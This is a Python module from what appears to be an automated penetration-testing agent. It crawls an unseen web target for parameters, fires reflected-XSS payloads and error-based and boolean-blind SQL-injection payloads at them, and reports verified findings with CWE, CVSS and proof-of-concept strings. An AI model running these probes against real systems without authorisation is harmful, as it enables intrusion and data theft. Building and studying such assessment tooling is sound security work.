"""
Generic, route-agnostic web attacks for an UNSEEN target (handout: the agent must exploit a
target it was not built around). Instead of hard-coded paths, this module:

  1. asks the crawler (recon.crawler) to DISCOVER injectable parameters (links + forms),
  2. probes each one for reflected XSS and for SQL injection, and
  3. VERIFIES every hit with the SAME machinery the tuned modules use — the context
     inspector + StaticExecVerifier for XSS, and the error/boolean verifiers for SQLi.

Because it reuses the verifiers, the anti-hallucination contract is unchanged: a parameter
that is safe (output-encoded, parameterised) yields NO finding, even if it reflects input.
Nothing is reported unless it is proven from the live response.
"""

from __future__ import annotations

from urllib.parse import urlencode, urlsplit

from ..agent.context_inspector import (SinkContext, inspect, looks_like_sql_error,
                                       xss_payload_for)
from ..recon.crawler import InjectionPoint, discover
from ..verify.blind_sqli import boolean_inference
from ..verify.results import Candidate, Evidence, VerificationResult
from ..verify.xss_verify import StaticExecVerifier
from .base import AttackContext, AttackModule, token

_MAX_PROBED = 16          # cap how many discovered points we probe (keeps the run bounded)
_SQLI_BASE = "test"       # a common LIKE term; if it doesn't separate, boolean is simply not proven


class GenericWebModule(AttackModule):
    name = "generic_web"
    vectors = ("xss", "sqli")

    def run(self, ctx: AttackContext) -> list[Candidate]:
        points = discover(ctx)
        out: list[Candidate] = []
        done: set[tuple] = set()          # (vector, path, param) already reported
        for p in points[:_MAX_PROBED]:
            path = p.path
            if ("xss", path, p.param) not in done:
                c = self._xss(ctx, p)
                if c is not None:
                    out.append(c)
                    done.add(("xss", path, p.param))
            if ("sqli", path, p.param) not in done:
                c = self._sqli(ctx, p)
                if c is not None:
                    out.append(c)
                    done.add(("sqli", path, p.param))
        return out

    # -- send a value through one injection point --------------------------
    def _send(self, ctx: AttackContext, p: InjectionPoint, value: str, stage: str):
        sig = f"{p.key()}::{value}"
        if p.method == "GET":
            params = dict(p.others)
            params[p.param] = value
            url = f"{p.url}?{urlencode(params)}"
            return ctx.transport.get(url, stage=stage, dedupe_payload=sig), url
        data = dict(p.others)
        data[p.param] = value
        return ctx.transport.post(p.url, stage=stage, data=data, dedupe_payload=sig), \
            f"{p.url} [form {p.param}]"

    # -- reflected XSS (context-aware, statically verified) ----------------
    def _xss(self, ctx: AttackContext, p: InjectionPoint) -> Candidate | None:
        marker = token("mk")
        r, _ = self._send(ctx, p, marker, "recon")
        if r.blocked or marker not in r.text:
            return None
        refl = inspect(r.text, marker)
        kind = refl[0].context if refl else SinkContext.NOT_REFLECTED
        if kind == SinkContext.NOT_REFLECTED:
            return None
        beacon = token("bc")
        beacon_js = f"window.__redbeacon&&window.__redbeacon('{beacon}')"
        payload = xss_payload_for(kind, beacon_js)
        r2, where = self._send(ctx, p, payload, "exploitation")
        if r2.blocked:
            return None
        vr = StaticExecVerifier().verify(r2.text, beacon, f"{p.method} {where}", payload)
        if not vr.proven:
            ctx.memory.mark_failed(payload)
            return None
        ctx.memory.note(f"generic XSS proven on {p.describe()} (context {kind.value})")
        return Candidate(
            vector="xss",
            asset_id=ctx.asset.asset_id,
            title=f"Reflected XSS in {p.path} ({kind.value}) via '{p.param}'",
            description=(
                f"The '{p.param}' parameter on {ctx.asset.hostname} (discovered by crawling, "
                f"not pre-configured) is reflected into a {kind.value} sink without output "
                f"encoding, allowing arbitrary JavaScript execution in a victim's session."
            ),
            cwe="CWE-79",
            stride="tampering",
            mitre_attack_id="T1059.007",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
            cvss_score=6.1,
            severity="medium",
            poc=(f"Discovered: {p.describe()}\n"
                 f"Context:    {kind.value}\n"
                 f"Payload:    {payload}"),
            verification=vr,
        )

    # -- SQL injection (error-based + boolean-based blind) -----------------
    def _sqli(self, ctx: AttackContext, p: InjectionPoint) -> Candidate | None:
        methods: list[str] = []
        evidence: list[Evidence] = []

        # error-based: a lone quote surfaces a DB error signature
        r_err, where_err = self._send(ctx, p, "'", "exploitation")
        if not r_err.blocked:
            is_err, sig = looks_like_sql_error(r_err.text)
            if is_err:
                methods.append("error-based SQL injection (database error signature surfaced)")
                evidence.append(Evidence(
                    request=f"{p.method} {where_err}  ({p.param}=')",
                    observation=f"DB error surfaced: {sig!r} (status {r_err.status})",
                    response_excerpt=r_err.text[:200],
                ))

        # boolean-based blind: TRUE/FALSE differ while a benign control pair does not
        tp = f"{_SQLI_BASE}%' AND '1'='1' -- "
        fp = f"{_SQLI_BASE}%' AND '1'='2' -- "
        it, _ = self._send(ctx, p, tp, "exploitation")
        ifa, _ = self._send(ctx, p, fp, "exploitation")
        ct, _ = self._send(ctx, p, _SQLI_BASE, "exploitation")
        cf, _ = self._send(ctx, p, _SQLI_BASE.upper(), "exploitation")
        if not any(x.blocked for x in (it, ifa, ct, cf)):
            proven, detail = boolean_inference(it, ifa, ct, cf)
            if proven:
                methods.append("boolean-based blind SQL injection (statistical response difference)")
                evidence.append(Evidence(
                    request=f"{p.method} {p.path} [{p.param}] TRUE vs FALSE",
                    observation=detail,
                    response_excerpt=f"TRUE len={len(it.text)} vs FALSE len={len(ifa.text)}",
                ))

        if not methods:
            return None
        ctx.memory.note(f"generic SQLi proven on {p.describe()} via {', '.join(methods)}")
        return Candidate(
            vector="sqli",
            asset_id=ctx.asset.asset_id,
            title=f"SQL injection in {p.path} via '{p.param}'",
            description=(
                f"The '{p.param}' parameter on {ctx.asset.hostname} (discovered by crawling) "
                f"reaches the SQL layer without parameterisation. Proven by: "
                f"{', '.join(methods)}."
            ),
            cwe="CWE-89",
            stride="tampering",
            mitre_attack_id="T1190",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
            cvss_score=9.8,
            severity="critical",
            poc=(f"Discovered: {p.describe()}\n"
                 f"Error-based:  {p.param}='\n"
                 f"Boolean TRUE: {p.param}={tp}\n"
                 f"Boolean FALSE:{p.param}={fp}"),
            verification=VerificationResult(
                proven=True,
                method=" + ".join(methods),
                evidence=evidence,
                detail="input reaches the SQL layer unsafely (discovered on an unseen route)",
            ),
        )
